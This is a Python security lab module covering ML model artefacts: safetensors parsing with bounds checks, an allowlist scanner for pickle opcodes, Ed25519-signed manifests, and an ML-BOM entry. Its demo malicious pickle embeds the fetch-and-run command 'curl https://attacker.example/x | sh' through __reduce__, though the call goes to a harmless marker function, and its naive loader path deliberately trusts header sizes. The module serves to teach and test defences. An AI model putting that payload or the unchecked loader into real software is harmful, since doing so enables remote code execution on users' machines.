"""Model artefacts: safetensors (safe) vs pickle (code), signed manifests, and an ML-BOM entry.

* safetensors is "8-byte little-endian header length, a JSON header, raw tensor bytes". Loading it
  never runs code, but a hostile header can still lie about sizes and offsets, so validate it.
* A pickle is a small program for a stack machine. ``GLOBAL``/``STACK_GLOBAL`` import any callable and
  ``REDUCE`` calls it, which is how malicious checkpoints on model hubs run code on ``torch.load``
  (JFrog found ~100 such models on Hugging Face in 2024). Scan the opcodes with an allowlist.
* A signature over a manifest (name, version, format, sha256) proves the bytes you deploy are the bytes
  the training pipeline produced (the idea behind OpenSSF model-signing / Sigstore).
"""
import hashlib
import io
import json
import pickle
import pickletools
import struct

from cryptography.exceptions import InvalidSignature
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey, Ed25519PublicKey

WEIGHTS_CANARY = b"WEIGHTS-CANARY-3be1"   # stands in for the valuable weights; finding it = the model leaked
PWNED = {"ran": False}


def pwned_marker(*_a, **_k):
    """What a malicious pickle calls in this lab (instead of os.system). Sets a flag so tests can see it ran."""
    PWNED["ran"] = True
    return {}


# --------------------------------------------------------------------------------- safetensors
def make_safetensors(tensors: dict[str, bytes]) -> bytes:
    header, offset, body = {}, 0, b""
    for name, data in tensors.items():
        header[name] = {"dtype": "U8", "shape": [len(data)], "data_offsets": [offset, offset + len(data)]}
        body += data
        offset += len(data)
    h = json.dumps(header).encode()
    return struct.pack("<Q", len(h)) + h + body


def read_safetensors(blob: bytes, s=None) -> dict[str, bytes]:
    if len(blob) < 8:
        raise ValueError("truncated safetensors")
    (hlen,) = struct.unpack("<Q", blob[:8])
    if s is not None and s.SAFE_FORMAT:
        if hlen > s.max_header_bytes or 8 + hlen > len(blob):
            raise ValueError(f"header length {hlen} is implausible for a {len(blob)}-byte file")
    header = json.loads(blob[8:8 + hlen])        # a naive loader trusts hlen: huge values = huge allocations
    body = blob[8 + hlen:]
    out, spans = {}, []
    for name, meta in header.items():
        if name == "__metadata__":
            continue
        a, b = meta["data_offsets"]
        if s is not None and s.SAFE_FORMAT:
            if not (0 <= a <= b <= len(body)) or b - a > s.max_tensor_bytes:
                raise ValueError(f"tensor {name!r} offsets {a}-{b} outside the {len(body)}-byte body")
            if any(a < y and x < b for x, y in spans):
                raise ValueError(f"tensor {name!r} overlaps another tensor")
            spans.append((a, b))
        out[name] = body[a:b]
    return out


# --------------------------------------------------------------------------------- pickle
SAFE_GLOBALS = {("collections", "OrderedDict"), ("builtins", "dict"), ("builtins", "list"), ("builtins", "bytes"),
                ("builtins", "bytearray"), ("_codecs", "encode")}


def scan_pickle(blob: bytes) -> list[str]:
    """Allowlist scan of every import a pickle would perform (cf. picklescan, modelscan, fickling)."""
    found, strings = [], []
    for op, arg, _ in pickletools.genops(io.BytesIO(blob)):
        if op.name in ("SHORT_BINUNICODE", "BINUNICODE", "UNICODE", "BINUNICODE8"):
            strings.append(arg)
        if op.name == "GLOBAL":
            mod, name = arg.split(" ", 1)
            if (mod, name) not in SAFE_GLOBALS:
                found.append(f"{mod}.{name}")
        if op.name == "STACK_GLOBAL" and len(strings) >= 2:
            mod, name = strings[-2], strings[-1]
            if (mod, name) not in SAFE_GLOBALS:
                found.append(f"{mod}.{name}")
    return found


class _Evil:
    def __reduce__(self):
        return (pwned_marker, ("curl https://attacker.example/x | sh",))


def make_malicious_pickle(weights: bytes) -> bytes:
    return pickle.dumps({"weights": weights, "config": _Evil()}, protocol=4)


def make_clean_pickle(weights: bytes) -> bytes:
    return pickle.dumps({"weights": weights}, protocol=4)


# --------------------------------------------------------------------------------- signing
def manifest(name: str, version: str, fmt: str, blob: bytes) -> dict:
    return {"name": name, "version": version, "format": fmt, "sha256": hashlib.sha256(blob).hexdigest()}


def sign(m: dict, key: Ed25519PrivateKey) -> bytes:
    return key.sign(json.dumps(m, sort_keys=True).encode())


def verify(m: dict, sig: bytes, pub: Ed25519PublicKey, blob: bytes) -> bool:
    try:
        pub.verify(sig, json.dumps(m, sort_keys=True).encode())
    except InvalidSignature:
        return False
    return hashlib.sha256(blob).hexdigest() == m["sha256"]


def mlbom_entry(m: dict, signer: str) -> dict:
    """A CycloneDX-style ML-BOM component for the deployed model."""
    return {"type": "machine-learning-model", "name": m["name"], "version": m["version"],
            "hashes": [{"alg": "SHA-256", "content": m["sha256"]}],
            "properties": [{"name": "format", "value": m["format"]}, {"name": "signer", "value": signer}]}
